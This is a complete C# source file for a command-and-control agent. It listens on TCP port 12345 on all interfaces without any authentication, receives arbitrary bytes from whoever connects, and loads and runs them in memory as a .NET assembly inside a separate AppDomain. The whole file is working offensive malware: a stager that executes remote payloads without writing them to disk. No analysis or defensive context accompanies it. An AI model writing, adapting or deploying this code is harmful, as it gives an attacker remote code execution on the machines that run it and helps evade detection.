using System;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;

// Helper living inside the new AppDomain
public class AssemblyRunner : MarshalByRefObject {
    public void Run(byte[] assemblyBytes) {
        Assembly asm = Assembly.Load(assemblyBytes);

        MethodInfo entry = asm.EntryPoint;
        if (entry == null) {
            // fall back: find any public static Main (e.g. if payload is a .dll)
            foreach (Type t in asm.GetTypes()) {
                MethodInfo m = t.GetMethod("Main",
                    BindingFlags.Public | BindingFlags.Static);
                if (m != null) { entry = m; break; }
            }
        }
        if (entry == null) {
            Console.WriteLine("[!] No entry point found in payload");
            return;
        }

        if (entry.GetParameters().Length == 0)
            entry.Invoke(null, null);
        else
            entry.Invoke(null, new object[] { new string[0] });
    }
}

class C2Agent {
    public static void Main(string[] args) {
        TcpListener listener = new TcpListener(IPAddress.Any, 12345);
        listener.Start();
        Console.WriteLine("C2 Agent listening on port 12345...");

        TcpClient client = listener.AcceptTcpClient();
        NetworkStream stream = client.GetStream();

        // Receive payload byte-for-byte until EOF
        byte[] payload;
        using (MemoryStream ms = new MemoryStream()) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = stream.Read(buf, 0, buf.Length)) > 0)
                ms.Write(buf, 0, n);
            payload = ms.ToArray();
        }
        Console.WriteLine("[*] Received " + payload.Length + " bytes of assembly");

        // Load + run inside a new AppDomain, then unload it
        AppDomain domain = AppDomain.CreateDomain("PayloadDomain");
        try {
            AssemblyRunner runner = (AssemblyRunner)domain.CreateInstanceAndUnwrap(
                typeof(AssemblyRunner).Assembly.FullName,
                typeof(AssemblyRunner).FullName);
            runner.Run(payload);
        } catch (Exception ex) {
            Console.WriteLine("[!] " + ex.GetType().Name + ": " + ex.Message);
        } finally {
            AppDomain.Unload(domain);
            Console.WriteLine("[+] AppDomain unloaded");
        }

        client.Close();
        listener.Stop();
    }
}
